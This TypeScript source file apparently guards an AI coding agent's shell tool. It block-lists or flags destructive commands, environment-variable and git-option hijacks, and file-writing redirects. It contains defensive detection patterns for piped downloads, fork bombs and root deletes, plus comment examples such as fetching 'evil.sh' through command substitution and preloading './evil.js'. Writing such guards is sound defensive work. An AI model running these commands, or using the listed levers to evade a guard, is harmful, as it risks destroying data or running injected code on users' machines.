/**
 * Pure helpers for the `run_command` agent tool.
 *
 * SECURITY MODEL — read this before relying on anything below.
 *
 * The real security boundary of `run_command` is the explicit user approval that
 * every call requires (see `ToolApprovalBroker`), plus the reduced child
 * environment built in `./shellRunner`. This module is a *heuristic* layer on top
 * of that approval, not a sandbox:
 *
 * - The command is spawned with `shell: true`, so the "command" is an arbitrary
 *   shell script. Any pattern list can be bypassed by quoting, aliases, `eval`,
 *   `$(...)`, base64 payloads, a script file, a wrapper binary, etc.
 * - A blocklist therefore only stops the obvious copy-paste disasters. It must
 *   never be described as, or relied on as, a containment mechanism.
 * - `assessCommand` adds a second, weaker signal: commands whose binaries are not
 *   on the tool-chain allowlist are still allowed, but the approval card warns
 *   about them, so the user sees that the command is not a routine build step.
 * - The third signal lists destructive *subcommands* (`rm -r`, `git clean -fdx`,
 *   `git reset --hard`, archive extraction, bare network downloads). They are
 *   warned about, never blocked: blocking them would break ordinary workflows,
 *   and the approval prompt stays the only real gate.
 * - The rules match raw text, so `assessCommand` first strips git's global
 *   options (`git -C dir`, `git -c k=v`, `git --no-pager`). Without that a single
 *   option hid the subcommand from every `git <subcommand>` rule, force pushes
 *   included.
 * - Stripping is only for matching. Git options that reconfigure what the command
 *   executes (`--exec-path`, `-c alias.*`, `-c core.hooksPath=...`,
 *   `-c filter.*`, `-c protocol.*`) are inspected on the raw text and blocked:
 *   the approval card shows a command, and git can be pointed at code the card
 *   does not mention.
 * - Two more findings are reported, because neither can be called safe: a
 *   redirect that writes to a file (`echo x > src/app.ts` reaches the filesystem
 *   past the path policies, which only cover the file tools), and a `VAR=value`
 *   prefix that changes how the child runs (`NODE_OPTIONS`, `npm_config_*`,
 *   `GIT_*` are allowed through the inherited environment filter, so an inline
 *   assignment reaches the same levers). `shape` marks scripts that use shell
 *   features (command substitution, subshells, wrappers) no rule can follow.
 * - None of the above decides whether an approval may be remembered, but
 *   `isReplayableCommand` gates exactly that: an `allow` verdict, a `simple`
 *   shape and no warning at all are the price for "allow all in this chat" on a
 *   command text. It is not a weakening of the guard - the first call still needs
 *   an explicit approval, the remembered key is the exact text, it is dropped
 *   when the workspace files that decide what a command runs change (see
 *   `ToolApprovalBroker.clearCommandApprovals`), and anything the guard flags keeps
 *   asking on every call.
 *
 * This module deliberately has no `vscode` dependency so the guard, the timeout
 * clamping and the result formatting can be unit tested.
 */
import {
	DEFAULT_AGENT_COMMAND_TIMEOUT_SECONDS,
	MAX_AGENT_COMMAND_CHARS,
	MAX_AGENT_COMMAND_OUTPUT_CHARS,
	MAX_AGENT_COMMAND_TIMEOUT_SECONDS,
	MIN_AGENT_COMMAND_TIMEOUT_SECONDS,
} from "../config/limits";
import { maskSecrets } from "../utils/contextSecurity";
import { truncateTextKeepingTail } from "../utils/textLimits";

export interface ShellCommandResult {
	exitCode: number | null;
	stdout: string;
	stderr: string;
	timedOut: boolean;
	aborted: boolean;
}

export interface BlockedCommandRule {
	/** Human readable reason surfaced to the model and to the user. */
	label: string;
	pattern: RegExp;
}

// Obvious destructive commands. This is a convenience guard for the approval
// flow, NOT a security boundary: see the module header.
export const BLOCKED_COMMAND_RULES: readonly BlockedCommandRule[] = [
	{
		// `$HOME` is matched with optional surrounding quotes, so `rm -rf "$HOME"`
		// is caught as well as the unquoted flavour.
		label: "recursive delete of the filesystem root or the home directory",
		pattern:
			/\brm\b[^\n;&|]*(?:--no-preserve-root|(?:^|[\s"'])\/(?:[\s"']|$|\*)|(?:^|[\s"'])~\/?(?:[\s"']|$)|(?:^|[\s"'])\$(?:HOME|\{HOME\})[\s"']*(?:$|\/))/,
	},
	{
		// Deleting the directory the command runs in wipes the workspace itself.
		// `rm -rf ./dist` and `rm -rf .next` stay allowed: the dot must stand alone.
		label: "recursive delete of the current working directory",
		pattern: /\brm\b[^\n;&|]*(?:^|\s)["']?\.{1,2}\/?["']?(?:\s|$)/,
	},
	{
		// Matches `/sbin/mkfs.ext4` as well as a bare `mkfs`.
		label: "filesystem creation",
		pattern: /(?:^|[\s/;&|])mkfs(?:\.\w+)?\b/,
	},
	{
		label: "raw write to a block device",
		pattern: /\bdd\b[^\n]*\bof=\s*\/dev\/|[>]\s*\/dev\/(?:sd|hd|nvme|disk|mmcblk)/,
	},
	{
		label: "fork bomb",
		pattern: /:\s*\(\s*\)\s*\{[^\n]*:\s*\|\s*:[^\n]*\}/,
	},
	{
		// `--force-with-lease` is the safe variant and must keep working. The `+`
		// prefix on a refspec (`git push origin +main`) is a force push too.
		label: "forced git push",
		pattern: /\bgit\s+push\b[^\n]*(?:--force(?!-with-lease)|(?:^|\s)-f(?:\s|$)|(?:^|\s)\+[^\s]+)/,
	},
	{
		label: "piping a download straight into an interpreter",
		pattern:
			/\b(?:curl|wget)\b[^\n|]*\|\s*(?:sudo\s+)?(?:sh|bash|zsh|dash|ksh|fish|python[0-9.]*|node|perl|ruby|php)\b/,
	},
	{
		label: "recursive permission change on the filesystem root",
		pattern: /\bch(?:mod|own)\b[^\n;&|]*(?:^|\s)\/(?:\s|$)/,
	},
	{
		label: "host shutdown or reboot",
		pattern:
			/(?:^|[;&|]\s*)(?:shutdown|reboot|poweroff|halt)\b|\bsudo\s+(?:shutdown|reboot|poweroff|halt)\b/,
	},
];

// Kept for callers that only need the raw patterns.
export const BLOCKED_COMMAND_PATTERNS: readonly RegExp[] = BLOCKED_COMMAND_RULES.map(
	(rule) => rule.pattern,
);

// Destructive but legitimate commands. Blocking them would break ordinary
// workflows (`rm -rf dist` before a build is routine), so they only add a warning
// to the approval card. The user approves them explicitly, one command at a time.
export const DESTRUCTIVE_COMMAND_RULES: readonly BlockedCommandRule[] = [
	{
		// `rm -rf *` deletes every entry of the directory the command runs in, so it
		// is checked before the generic recursive-delete rule to keep its label.
		label: "wildcard delete (rm)",
		pattern: /\brm\b[^\n;&|]*(?:^|[\s"'])\*+(?:[\s"']|$)/,
	},
	{
		label: "recursive or forced delete (rm)",
		pattern:
			/\brm\b[^\n;&|]*(?:\s-[a-zA-Z]*[rR][a-zA-Z]*\b|\s-[a-zA-Z]*f[a-zA-Z]*\b|\s--recursive\b|\s--force\b)/,
	},
	{
		label: "git clean removes untracked files",
		pattern: /\bgit\s+clean\b[^\n;&|]*(?:\s-{1,2}[a-zA-Z-]*f|\s--force\b)/,
	},
	{
		label: "git reset --hard discards commits and working tree changes",
		pattern: /\bgit\s+reset\b[^\n;&|]*--hard\b/,
	},
	{
		label: "discarding local changes",
		pattern: /\bgit\s+(?:checkout|restore)\b[^\n;&|]*(?:\s--\s|(?:^|\s)["']?\.{1,2}["']?(?:\s|$))/,
	},
	{
		// A download on its own is not destructive, but it reaches the network with
		// the extension's credentials in reach, so the card says so.
		label: "network download (curl/wget)",
		pattern: /\b(?:curl|wget)\b/,
	},
	{
		label: "archive extraction overwrites existing files",
		pattern: /\b(?:tar\b[^\n;&|]*\s-[a-zA-Z]*x|unzip\b)/,
	},
	{
		label: "recursive permission change",
		pattern: /\bch(?:mod|own)\b[^\n;&|]*\s-[a-zA-Z]*R\b/,
	},
];

// Binaries a build/format/lint/test workflow legitimately needs. Anything else is
// allowed but flagged to the user, because the approval is the real gate.
export const ALLOWED_BINARIES: ReadonlySet<string> = new Set([
	"awk",
	"cargo",
	"cat",
	"cd",
	"chmod",
	"chown",
	"cmp",
	"cp",
	"curl",
	"diff",
	"dotnet",
	"du",
	"echo",
	"eslint",
	"find",
	"git",
	"go",
	"grep",
	"head",
	"java",
	"jest",
	"jq",
	"ls",
	"make",
	"mkdir",
	"mocha",
	"mv",
	"node",
	"npm",
	"npx",
	"nvm",
	"pnpm",
	"prettier",
	"printenv",
	"pwd",
	"python",
	"python3",
	"rg",
	"rm",
	"rmdir",
	"rustc",
	"sed",
	"sort",
	"stat",
	"tail",
	"tar",
	"tee",
	"touch",
	"true",
	"tsc",
	"unzip",
	"vitest",
	"wc",
	"wget",
	"which",
	"yarn",
	"zip",
]);

export type CommandVerdict = "allow" | "warn" | "block";

/** Why a command landed in `warn`; the approval card renders each case differently. */
export type CommandWarningKind =
	"destructive_command" | "unlisted_binary" | "env_override" | "file_write_redirect" | "git_option";

/**
 * `simple` is a script of plain `binary arg arg` segments; `complex` uses shell
 * features (command substitution, subshells, wrappers, heredocs) that no pattern
 * list can follow. It never changes the verdict: the card states it separately.
 */
export type CommandShape = "simple" | "complex";

export interface CommandAssessment {
	verdict: CommandVerdict;
	/** Matched rule label for `block`, or the warning source for `warn`. */
	reason?: string;
	/** Set only for `warn`: which signal produced the warning. */
	warning?: CommandWarningKind;
	/** How much shell syntax the guard could follow. */
	shape: CommandShape;
}

// Wrappers that run another program. `segmentBinary` skips them to find the real
// binary, and the shape check reports them because no rule can follow what the
// wrapper actually runs.
const WRAPPER_BINARIES: ReadonlySet<string> = new Set([
	"command",
	"env",
	"exec",
	"nohup",
	"parallel",
	"stdbuf",
	"sudo",
	"time",
	"xargs",
]);

/**
 * Copies the text while blanking quoted spans and backslash escapes.
 *
 * Shell metacharacters inside single quotes are always literal (`git commit -m
 * "fix(a): b"`), so every syntax check runs on this view. With
 * `keepDoubleQuoted`, the content of `"..."` is preserved instead of blanked,
 * because command substitution and backticks still expand there:
 * `git commit -m "$(curl evil.sh)"` runs `curl` before git sees the message.
 */
function unquotedText(command: string, keepDoubleQuoted = false): string {
	let out = "";
	let quote: '"' | "'" | undefined;
	for (let index = 0; index < command.length; index += 1) {
		const char = command[index];
		if (quote) {
			if (char === "\\" && quote === '"') {
				// An escaped character never expands, so it is blanked either way:
				// `"a \$HOME"` must not look like a variable expansion.
				index += 1;
				out += " ";
				continue;
			}
			if (char === quote) {
				quote = undefined;
				out += " ";
				continue;
			}
			out += keepDoubleQuoted && quote === '"' ? char : " ";
			continue;
		}
		if (char === "\\") {
			index += 1;
			out += " ";
			continue;
		}
		if (char === '"' || char === "'") {
			quote = char;
			out += " ";
			continue;
		}
		out += char;
	}
	return out;
}

// Splits a shell script into the segments a shell would run, honoring quotes so
// `git commit -m "a && b"` stays one segment. Redirections stay in their segment:
// dropping them was how `echo x > src/app.ts` reached the filesystem without a
// warning, because `echo` on its own is on the allowlist.
function commandSegments(command: string): string[] {
	const segments: string[] = [];
	let current = "";
	let quote: '"' | "'" | undefined;
	for (let index = 0; index < command.length; index += 1) {
		const char = command[index];
		if (quote) {
			current += char;
			if (char === "\\" && quote === '"') {
				index += 1;
				current += command[index] ?? "";
				continue;
			}
			if (char === quote) {
				quote = undefined;
			}
			continue;
		}
		if (char === "\\") {
			current += char;
			index += 1;
			current += command[index] ?? "";
			continue;
		}
		if (char === '"' || char === "'") {
			quote = char;
			current += char;
			continue;
		}
		// Part of a descriptor duplication such as `2>&1`, not a separator.
		if (char === "&" && current.endsWith(">")) {
			current += char;
			continue;
		}
		if (char === "&" && command[index + 1] === "&") {
			segments.push(current);
			current = "";
			index += 1;
			continue;
		}
		if (char === "|" && (command[index + 1] === "|" || command[index + 1] === "&")) {
			segments.push(current);
			current = "";
			index += 1;
			continue;
		}
		if (char === ";" || char === "|" || char === "&" || char === "\n") {
			segments.push(current);
			current = "";
			continue;
		}
		current += char;
	}
	segments.push(current);
	return segments.map((segment) => segment.trim()).filter((segment) => segment.length > 0);
}

// Removes redirections from a segment so the binary stays visible. Only used for
// inspection: the assessment itself keeps the redirect, see `fileWriteTarget`.
function stripRedirects(segment: string): string {
	return (
		segment
			.replace(/\d*>&\s*\d*/g, " ")
			// `2>&1` and `> file` both write nothing when the target is /dev/null.
			.replace(/\d*>>?\s*(?:&?\d+|"[^"]*"|'[^']*'|[^\s|&;]+)?/g, " ")
			.trim()
	);
}

// Targets that discard output on purpose, so writing to them is not a file write.
const DISCARDED_REDIRECT_TARGET = /^(?:&?\d+|&?-|\/dev\/(?:null|stdout|stderr|tty|zero))$/;

/**
 * The path a segment redirects output to, if it writes a real file.
 *
 * `run_command` writes with the user's permissions and the file path policies
 * only cover the file tools, so `echo x > src/extension.ts` bypassed them
 * silently. It stays a warning, not a block: redirecting to `/dev/null` or a log
 * file is an ordinary build step the user can approve.
 */
function fileWriteTarget(segment: string): string | undefined {
	// Descriptor duplications first: `2>&1` is not a file write.
	const withoutDuplication = segment.replace(/\d*>&\s*\d*/g, " ");
	const pattern = /(?:\d*>>?|&>>?)\s*("[^"]*"|'[^']*'|[^\s|&;]+)/g;
	for (const match of withoutDuplication.matchAll(pattern)) {
		const raw = match[1] ?? "";
		const target = raw.replace(/^["']/, "").replace(/["']$/, "");
		if (!DISCARDED_REDIRECT_TARGET.test(target)) {
			return target || raw;
		}
	}
	return undefined;
}

// Variables an inline `VAR=value cmd` prefix can use to change what executes. The
// inherited environment filter in ./shellRunner keeps these on purpose (the model
// needs npm and git to work), which is exactly why an inline assignment deserves a
// warning: the shell sets the variable itself and the filter never sees it.
const EXECUTION_AFFECTING_ENV =
	/^(?:NODE_OPTIONS|NODE_PATH|NODE_REPL_EXTERNAL_MODULE|npm_config_.+|NPM_CONFIG_.+|GIT_(?:SSH_COMMAND|SSH|ASKPASS|EXTERNAL_DIFF|PAGER|EDITOR|SEQUENCE_EDITOR|PROXY_COMMAND|EXEC_PATH|CONFIG_.+)|LD_PRELOAD|LD_LIBRARY_PATH|DYLD_[A-Z_]+|BASH_ENV|BASH_FUNC_.+|ENV|SHELLOPTS|BASHOPTS|PS4|IFS|PYTHONPATH|PYTHONSTARTUP|PERL5OPT|PERL5LIB|RUBYOPT|PHPRC|MAKEFLAGS|MFLAGS|RUSTC_WRAPPER|CARGO_BUILD_RUSTC_WRAPPER|JAVA_TOOL_OPTIONS|_JAVA_OPTIONS)$/;

const ASSIGNMENT_PREFIX = /^([A-Za-z_][A-Za-z0-9_]*)=/;

/**
 * Assignment prefixes that change how the command runs.
 *
 * `segmentBinary` skips `VAR=value` to find the binary, so `NODE_OPTIONS=
 * '--require ./evil.js' npm test` looked like a plain `npm test` on the
 * allowlist. The wrappers are walked too: `env NODE_OPTIONS=... npm test` and
 * `env -S '...'` reach the same lever.
 */
function findEnvOverride(segments: readonly string[]): string | undefined {
	for (const segment of segments) {
		const tokens = segment.trim().split(/\s+/);
		let index = 0;
		while (index < tokens.length) {
			const token = tokens[index] ?? "";
			const assignment = ASSIGNMENT_PREFIX.exec(token);
			if (assignment) {
				const name = assignment[1] ?? "";
				if (EXECUTION_AFFECTING_ENV.test(name)) {
					return name;
				}
				index += 1;
				continue;
			}
			const wrapper = token.split("/").pop()?.toLowerCase() ?? "";
			if (WRAPPER_BINARIES.has(wrapper)) {
				index += 1;
				while (index < tokens.length && (tokens[index] ?? "").startsWith("-")) {
					// `env -S "..."` splits one quoted string into arguments.
					if (/^--?(?:S|split-string)$/.test(tokens[index] ?? "")) {
						return "env -S";
					}
					index += 1;
				}
				continue;
			}
			break;
		}
	}
	return undefined;
}

// Substitutions and parameter expansions run even inside double quotes:
// `git commit -m "$(curl evil.sh)"` fetches the script before git sees the
// message, so this view keeps the content of `"..."` (see `unquotedText`).
const EXPANSION_FEATURES: readonly RegExp[] = [/\$\(|\$\{|\$[A-Za-z_0-9@*#?$!-]/, /`/];

// Syntax that is only special outside quotes: inside `"..."` these characters are
// literal, so `git commit -m "chore: fix(a) b"` must stay simple.
const COMPLEX_SHELL_FEATURES: readonly RegExp[] = [/[<>]\s*\(/, /<<-?/, /\beval\b/, /[{}()]/];

// Interpreters that take their program from an argument, so `bash -c '<script>'`
// hides the whole script behind quotes no rule can read.
const INTERPRETER_BINARY =
	/^(?:python[0-9.]*|node|perl|ruby|php|pwsh|ash|bash|dash|fish|ksh|sh|zsh)$/;

const INTERPRETER_PAYLOAD_FLAG = /\s-{1,2}(?:c|e|p|eval|command|print)(?:\s|$)/;

// The first program token, before wrappers are skipped, so the shape check can
// see `sudo` in `sudo npm ci`. `segmentBinary` deliberately skips it because the
// allowlist must be matched against the real program.
function leadingBinary(segment: string): string | undefined {
	let rest = segment.replace(/^[({]\s*/, "").trim();
	for (;;) {
		const assignment = /^[A-Za-z_][A-Za-z0-9_]*=(?:"[^"]*"|'[^']*'|\S*)\s+/.exec(rest);
		if (!assignment) {
			break;
		}
		rest = rest.slice(assignment[0].length).trim();
	}
	return /^[^\s]+/.exec(rest)?.[0].split("/").pop()?.toLowerCase();
}

function commandShape(segments: readonly string[]): CommandShape {
	for (const segment of segments) {
		const expanded = unquotedText(segment, true);
		// `$'...'` and `$"..."` are expansions too, and the quote character itself
		// is gone from both views.
		if (/\$['"]/.test(segment) || EXPANSION_FEATURES.some((pattern) => pattern.test(expanded))) {
			return "complex";
		}
		const plain = unquotedText(segment);
		if (COMPLEX_SHELL_FEATURES.some((pattern) => pattern.test(plain))) {
			return "complex";
		}
		const binary = leadingBinary(segment);
		if (!binary) {
			continue;
		}
		if (WRAPPER_BINARIES.has(binary)) {
			return "complex";
		}
		if (INTERPRETER_BINARY.test(binary) && INTERPRETER_PAYLOAD_FLAG.test(plain)) {
			return "complex";
		}
	}
	return "simple";
}

// Git options that decide *what* executes, not how it is printed. They must be
// matched on the raw text: `stripGitGlobalOptions` removes them before the shared
// rules can see them, which would report `git --exec-path=/tmp/evil status` as a
// plain `git status`.
const BLOCKED_GIT_OPTION_RULES: readonly BlockedCommandRule[] = [
	{
		label: "git --exec-path runs git binaries from an arbitrary directory",
		pattern: /\bgit\b[^\n;&|]*--exec-path/,
	},
	{
		// `-c alias.x=!cmd` turns a git subcommand into a shell command, and the
		// hooks/filter/protocol keys make git run a program named in the override.
		label: "git -c override makes git run an external command",
		pattern:
			/\bgit\b[^\n;&|]*\s-c\s*(?:"|')?(?:alias\.|core\.(?:hooksPath|fsmonitor|sshCommand|gitProxy|alternateRefsCommand|attributesFile)|filter\.|protocol\.|uploadpack)/i,
	},
	{
		// Not `-u`: that is `git push -u origin main`, and a false positive here
		// would be a hard block on an everyday command.
		label: "git --upload-pack runs a program named in the command",
		pattern: /\bgit\b[^\n;&|]*--upload-pack/,
	},
];

// Inline git options that point the subcommand at another repository. The card
// shows them verbatim and they run no new code, so they are a warning.
const GIT_REPOSITORY_OVERRIDE = /\bgit\b[^\n;&|]*(?:--git-dir|--work-tree)/;

// Extracts the binary a segment runs, skipping `VAR=value` prefixes and wrappers
// such as `sudo npm test`.
function segmentBinary(segment: string): string | undefined {
	let rest = segment.replace(/^[({]\s*/, "").trim();
	for (;;) {
		const assignment = /^[A-Za-z_][A-Za-z0-9_]*=(?:"[^"]*"|'[^']*'|\S*)\s+/.exec(rest);
		if (assignment) {
			rest = rest.slice(assignment[0].length).trim();
			continue;
		}
		const wrapper = /^(?:sudo|env|time|nohup|command|exec)\s+(?:-\S+\s+)*/.exec(rest);
		if (wrapper) {
			rest = rest.slice(wrapper[0].length).trim();
			continue;
		}
		break;
	}
	const token = /^[^\s]+/.exec(rest)?.[0];
	if (!token) {
		return undefined;
	}
	return token.split("/").pop()?.toLowerCase();
}

// A single global git option that may sit between the binary and the subcommand.
// The value of `-C` / `-c` / `--git-dir` may be quoted or attached to the flag,
// so both flavours are covered.
const GIT_GLOBAL_OPTION_SOURCE = String.raw`(?:\s+(?:-[Cc]\s*(?:"[^"]*"|'[^']*'|\S+)|--(?:git-dir|work-tree|namespace|exec-path)(?:=\S+|\s+(?:"[^"]*"|'[^']*'|\S+))|--(?:no-pager|paginate|no-optional-locks|literal-pathspecs|no-replace-objects|version|help)))`;

const GIT_GLOBAL_OPTIONS = new RegExp(String.raw`\bgit\b(?:${GIT_GLOBAL_OPTION_SOURCE})*`, "g");

/**
 * Removes git's global options so the subcommand rules can see the subcommand.
 *
 * Git accepts options between the binary and the subcommand (`git -C dir clean
 * -fdx`, `git -c core.pager=cat push --force`, `git --no-pager push origin
 * +main`). Every rule below matches `git` immediately followed by its
 * subcommand, so before this normalization a single global option silently
 * downgraded the rule: `git -c ... push --force` was not even a warning, it was
 * a plain `allow`. The result is only used for matching, never executed.
 */
export function stripGitGlobalOptions(command: string): string {
	return command.replace(GIT_GLOBAL_OPTIONS, "git");
}

// Classifies a command: `block` for the destructive patterns above, `warn` for a
// destructive-but-legitimate subcommand, a binary outside the tool-chain
// allowlist, an execution-changing environment override, a redirect that writes a
// file or a repository-overriding git option, `allow` otherwise.
export function assessCommand(command: string): CommandAssessment {
	const segments = commandSegments(command);
	const shape = commandShape(segments);
	// Git options are inspected before normalization: stripping them first hid
	// `git --exec-path=/tmp/evil status` behind a plain `git status`.
	for (const rule of BLOCKED_GIT_OPTION_RULES) {
		if (rule.pattern.test(command)) {
			return { verdict: "block", reason: rule.label, shape };
		}
	}
	// The pattern tables are anchored on `git <subcommand>`, so the git global
	// options are dropped once here instead of teaching every rule about them.
	const normalized = stripGitGlobalOptions(command);
	for (const rule of BLOCKED_COMMAND_RULES) {
		if (rule.pattern.test(normalized)) {
			return { verdict: "block", reason: rule.label, shape };
		}
	}
	for (const rule of DESTRUCTIVE_COMMAND_RULES) {
		if (rule.pattern.test(normalized)) {
			return { verdict: "warn", reason: rule.label, warning: "destructive_command", shape };
		}
	}
	// A redirect writes with the user's permissions, and the file path policies
	// cover only the file tools: `echo x > src/extension.ts` must not look like a
	// plain `echo`. Warned about, never blocked: /dev/null and log files are
	// ordinary build steps the user can approve.
	for (const segment of segments) {
		const target = fileWriteTarget(segment);
		if (target) {
			return { verdict: "warn", reason: target, warning: "file_write_redirect", shape };
		}
	}
	const envOverride = findEnvOverride(segments);
	if (envOverride) {
		return { verdict: "warn", reason: envOverride, warning: "env_override", shape };
	}
	if (GIT_REPOSITORY_OVERRIDE.test(command)) {
		return { verdict: "warn", reason: "git --git-dir/--work-tree", warning: "git_option", shape };
	}
	for (const segment of segments) {
		const binary = segmentBinary(stripRedirects(segment));
		if (binary && !ALLOWED_BINARIES.has(binary)) {
			return { verdict: "warn", reason: binary, warning: "unlisted_binary", shape };
		}
	}
	return { verdict: "allow", shape };
}

export function isBlockedCommand(command: string): boolean {
	return assessCommand(command).verdict === "block";
}

/**
 * Single normalization for the approval key, the approval card and the guard
 * cache. Trimming and the length cap are applied in one place: a stray trailing
 * space would otherwise miss the cache, and the card would show more text than
 * the remembered key actually covers.
 *
 * Call it on already validated text only. The length cap can cut a script in the
 * middle, so `isReplayableCommand` must run on the raw command instead.
 */
export function normalizeCommandText(command: string): string {
	return command.trim().slice(0, MAX_AGENT_COMMAND_CHARS);
}

/**
 * Whether an approval may be remembered for exactly this text inside one chat.
 *
 * This is not a weakening of the guard: the command still needs an explicit user
 * approval, the remembered key never survives a workspace change (see
 * `ToolApprovalBroker.clearCommandApprovals`), and anything the guard flags keeps
 * asking on every single call. Only commands the guard fully understood qualify,
 * i.e. `allow` with a `simple` shape and no warning at all.
 */
export function isReplayableCommand(command: string): boolean {
	// The raw text is assessed on purpose: truncating first could drop the tail of
	// a long `npm test && curl ...` and make a compound script look simple.
	const trimmed = command.trim();
	if (!trimmed) {
		return false;
	}
	const assessment = assessCommand(trimmed);
	return assessment.verdict === "allow" && assessment.shape === "simple" && !assessment.warning;
}

/** Tool arguments `run_command` accepts; anything else is a protocol mistake. */
export const RUN_COMMAND_ARG_NAMES: readonly string[] = ["command", "timeoutSeconds"];

/**
 * Keys the model sent that the tool does not declare.
 *
 * The approval card renders `args.command`, so a stray `path` argument is
 * invisible in the prompt while the command still runs. Rejecting unknown keys
 * keeps "what the user approves" and "what executes" the same object, and tells
 * the model to put the whole script into `command`.
 */
export function unsupportedCommandArgs(args: Record<string, unknown>): string[] {
	return Object.keys(args).filter((key) => !RUN_COMMAND_ARG_NAMES.includes(key));
}

// Clamps a model supplied timeout (seconds) into the configured bounds.
export function clampCommandTimeout(input: unknown): number {
	return typeof input === "number" && Number.isFinite(input)
		? Math.min(
				MAX_AGENT_COMMAND_TIMEOUT_SECONDS,
				Math.max(MIN_AGENT_COMMAND_TIMEOUT_SECONDS, Math.floor(input)),
			)
		: DEFAULT_AGENT_COMMAND_TIMEOUT_SECONDS;
}

// Command output keeps its tail: the failure of a build or a test run is printed
// last, so a head-only cut would hide the only lines that explain the result.
export function truncateCommandOutput(
	text: string,
	limit: number = MAX_AGENT_COMMAND_OUTPUT_CHARS,
): { content: string; charsConsumed: number } {
	const content = truncateTextKeepingTail(text, limit);
	return { content, charsConsumed: content.length };
}

// Renders the tool result text fed back to the model for one command run.
export function formatShellCommandResult(
	command: string,
	result: ShellCommandResult,
	timeoutSeconds: number,
): { content: string; charsConsumed: number } {
	const maskedCommand = maskSecrets(command);
	const sections = [
		`$ ${maskedCommand}`,
		result.aborted
			? "status: aborted by the user"
			: result.timedOut
				? `status: timed out after ${timeoutSeconds}s`
				: `status: exit code ${result.exitCode ?? "unknown"}`,
	];
	// Captured streams are masked as well: `git remote -v`, `cat .env` and
	// `printenv` echo credentials back, and that output is fed straight to the model.
	const stdout = maskSecrets(result.stdout).trim();
	const stderr = maskSecrets(result.stderr).trim();
	if (stdout) {
		sections.push("stdout:", stdout);
	}
	if (stderr) {
		sections.push("stderr:", stderr);
	}
	if (!stdout && !stderr) {
		sections.push("no output");
	}
	return truncateCommandOutput(sections.join("\n"), MAX_AGENT_COMMAND_OUTPUT_CHARS);
}
